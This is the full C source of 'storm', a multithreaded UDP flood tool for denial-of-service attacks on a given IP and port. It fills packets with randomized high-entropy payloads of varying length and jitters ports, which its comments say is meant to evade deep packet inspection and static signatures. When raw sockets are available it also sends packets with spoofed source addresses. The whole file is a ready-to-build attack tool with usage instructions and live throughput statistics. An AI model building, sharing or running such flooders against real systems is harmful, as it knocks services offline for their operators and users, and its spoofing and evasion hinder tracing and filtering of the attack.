// storm.c — high-entropy randomized payload flooder (UDP + raw spoof)
// build: gcc -O3 -pthread storm.c -o storm
// usage: ./storm <ip> <port> <time> <threads>

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <stdint.h>
#include <time.h>
#include <pthread.h>
#include <fcntl.h>
#include <errno.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <netinet/ip.h>
#include <netinet/udp.h>
#include <arpa/inet.h>

static char     g_ip[64];
static uint16_t g_port;
static time_t   g_end;
static volatile uint64_t g_pkts = 0;
static volatile uint64_t g_bytes = 0;
static volatile int g_have_raw = 0;

struct td {
    int      id;
    uint32_t s[4];   /* xoshiro128++ state */
    int      raw_fd;
    int      udp_fd;
};

static inline uint32_t rotl(uint32_t x, int k) { return (x << k) | (x >> (32 - k)); }

static inline uint32_t xoshiro(uint32_t s[4]) {
    uint32_t r = rotl(s[1] * 5, 7) * 9;
    uint32_t t = s[1] << 9;
    s[2] ^= s[0]; s[3] ^= s[1]; s[1] ^= s[2]; s[0] ^= s[3];
    s[2] ^= t; s[3] = rotl(s[3], 11);
    return r;
}

static void seed_state(uint32_t s[4], uint64_t seed) {
    for (int i = 0; i < 4; i++) {
        seed += 0x9E3779B97F4A7C15ULL;
        uint64_t z = seed;
        z = (z ^ (z >> 30)) * 0xBF58476D1CE4E5B9ULL;
        z = (z ^ (z >> 27)) * 0x94D049BB133111EBULL;
        s[i] = (uint32_t)(z ^ (z >> 31));
    }
    if (!(s[0] | s[1] | s[2] | s[3])) s[0] = 1;
}

static uint16_t csum(const void *data, int len) {
    const uint16_t *p = data;
    uint32_t s = 0;
    while (len > 1) { s += *p++; len -= 2; }
    if (len) s += *(const uint8_t *)p;
    while (s >> 16) s = (s & 0xFFFF) + (s >> 16);
    return (uint16_t)~s;
}

static void *worker(void *arg) {
    struct td *d = (struct td *)arg;
    struct sockaddr_in dst = {0};
    dst.sin_family = AF_INET;
    dst.sin_addr.s_addr = inet_addr(g_ip);
    dst.sin_port = htons(g_port);

    unsigned char payload[1450];
    unsigned char raw[2048];

    while (time(NULL) < g_end) {
        for (int b = 0; b < 64; b++) {
            /* variable length between 64 and 1400 — defeats fixed-size DPI */
            int len = 64 + (int)(xoshiro(d->s) % 1336);
            len &= ~3; /* 4-byte aligned */

            /* fill payload with high-entropy bytes */
            uint32_t *pw = (uint32_t *)payload;
            for (int i = 0; i < len / 4; i++) pw[i] = xoshiro(d->s);
            /* overwrite random prefix positions to break static signatures */
            int flips = 2 + (xoshiro(d->s) & 7);
            for (int f = 0; f < flips; f++) {
                int pos = xoshiro(d->s) % len;
                payload[pos] ^= (unsigned char)(xoshiro(d->s) & 0xFF);
            }

            uint16_t base_port = dst.sin_port;
            /* port jitter: 70% target port, 30% random */
            if ((xoshiro(d->s) % 10) < 7) {
                dst.sin_port = base_port;
            } else {
                dst.sin_port = htons(1024 + (xoshiro(d->s) % 64000));
            }

            if (sendto(d->udp_fd, payload, len, MSG_NOSIGNAL,
                       (struct sockaddr *)&dst, sizeof(dst)) > 0) {
                __sync_fetch_and_add(&g_pkts, 1);
                __sync_fetch_and_add(&g_bytes, len);
            }

            /* raw spoof layer if permitted */
            if (g_have_raw && d->raw_fd >= 0 && (b & 3) == 0) {
                struct iphdr  *iph = (struct iphdr *)raw;
                struct udphdr *udp = (struct udphdr *)(raw + sizeof(struct iphdr));
                int total = sizeof(struct iphdr) + sizeof(struct udphdr) + len;
                if (total > (int)sizeof(raw)) total = sizeof(raw);

                memset(raw, 0, total);
                iph->version  = 4;
                iph->ihl      = 5;
                iph->tot_len  = htons(total);
                iph->id       = htons(xoshiro(d->s) & 0xFFFF);
                iph->frag_off = 0;
                iph->ttl      = 64;
                iph->protocol = IPPROTO_UDP;
                /* spoof source IP in random RFC1918 / public space */
                uint32_t r = xoshiro(d->s);
                iph->saddr    = (r & 0xFF000000) | (xoshiro(d->s) & 0x00FFFFFF);
                iph->daddr    = dst.sin_addr.s_addr;
                iph->check    = 0;
                iph->check    = csum(iph, sizeof(struct iphdr));

                udp->source = htons(1024 + (xoshiro(d->s) % 64000));
                udp->dest   = htons(g_port);
                udp->len    = htons(sizeof(struct udphdr) + len);
                udp->check  = 0;

                memcpy(raw + sizeof(struct iphdr) + sizeof(struct udphdr), payload, len);

                struct sockaddr_in sin = {0};
                sin.sin_family = AF_INET;
                sin.sin_addr.s_addr = iph->daddr;
                sin.sin_port = udp->dest;

                if (sendto(d->raw_fd, raw, total, 0,
                           (struct sockaddr *)&sin, sizeof(sin)) > 0) {
                    __sync_fetch_and_add(&g_pkts, 1);
                    __sync_fetch_and_add(&g_bytes, total);
                }
            }
            dst.sin_port = base_port;
        }
    }
    return NULL;
}

static void *stats(void *arg) {
    (void)arg;
    uint64_t lp = 0, lb = 0;
    time_t lt = time(NULL);
    while (time(NULL) < g_end) {
        sleep(1);
        time_t now = time(NULL);
        uint64_t p = g_pkts, b = g_bytes;
        double dt = (double)(now - lt); if (dt < 0.1) dt = 1.0;
        printf("\r[+] %llu pps | %llu bps | %llu pkts | raw=%d",
               (unsigned long long)((p - lp) / dt),
               (unsigned long long)((b - lb) / dt),
               (unsigned long long)p, g_have_raw);
        fflush(stdout);
        lp = p; lb = b; lt = now;
    }
    printf("\n");
    return NULL;
}

int main(int argc, char **argv) {
    if (argc != 5) {
        printf("Usage: %s IP PORT TIME THREADS\n", argv[0]);
        return 1;
    }
    snprintf(g_ip, sizeof(g_ip), "%s", argv[1]);
    g_port = (uint16_t)atoi(argv[2]);
    int duration = atoi(argv[3]);
    int threads  = atoi(argv[4]);
    if (threads < 1) threads = 1;
    if (threads > 64) threads = 64;

    /* check raw capability once */
    int test_raw = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (test_raw >= 0) {
        g_have_raw = 1;
        close(test_raw);
    }

    g_end = time(NULL) + duration;
    printf("[*] storm -> %s:%u for %ds, %d threads, raw=%d\n",
           g_ip, g_port, duration, threads, g_have_raw);

    pthread_t *th = calloc(threads, sizeof(pthread_t));
    struct td *tds = calloc(threads, sizeof(struct td));
    pthread_t st;
    pthread_create(&st, NULL, stats, NULL);

    int started = 0;
    for (int i = 0; i < threads; i++) {
        tds[i].id = i;
        uint64_t seed = (uint64_t)time(NULL) ^ ((uint64_t)getpid() << 32) ^ (uint64_t)(i * 0x9E3779B97F4A7C15ULL);
        seed_state(tds[i].s, seed);

        tds[i].udp_fd = socket(AF_INET, SOCK_DGRAM, 0);
        int snd = 4 * 1024 * 1024;
        setsockopt(tds[i].udp_fd, SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
        int fl = fcntl(tds[i].udp_fd, F_GETFL, 0);
        fcntl(tds[i].udp_fd, F_SETFL, fl | O_NONBLOCK);

        if (g_have_raw) {
            tds[i].raw_fd = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
            if (tds[i].raw_fd >= 0) {
                int one = 1;
                setsockopt(tds[i].raw_fd, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one));
                int rb = 8 * 1024 * 1024;
                setsockopt(tds[i].raw_fd, SOL_SOCKET, SO_SNDBUF, &rb, sizeof(rb));
                int rfl = fcntl(tds[i].raw_fd, F_GETFL, 0);
                fcntl(tds[i].raw_fd, F_SETFL, rfl | O_NONBLOCK);
            }
        } else {
            tds[i].raw_fd = -1;
        }

        if (pthread_create(&th[started], NULL, worker, &tds[i]) == 0) {
            started++;
        } else {
            fprintf(stderr, "[-] thread %d failed: %s\n", i, strerror(errno));
            close(tds[i].udp_fd);
            if (tds[i].raw_fd >= 0) close(tds[i].raw_fd);
        }
    }
    printf("[*] started %d/%d threads\n", started, threads);

    for (int i = 0; i < started; i++) pthread_join(th[i], NULL);
    pthread_join(st, NULL);

    for (int i = 0; i < started; i++) {
        close(tds[i].udp_fd);
        if (tds[i].raw_fd >= 0) close(tds[i].raw_fd);
    }
    free(th); free(tds);
    printf("[+] done: %llu pkts, %llu bytes\n",
           (unsigned long long)g_pkts, (unsigned long long)g_bytes);
    return 0;
}
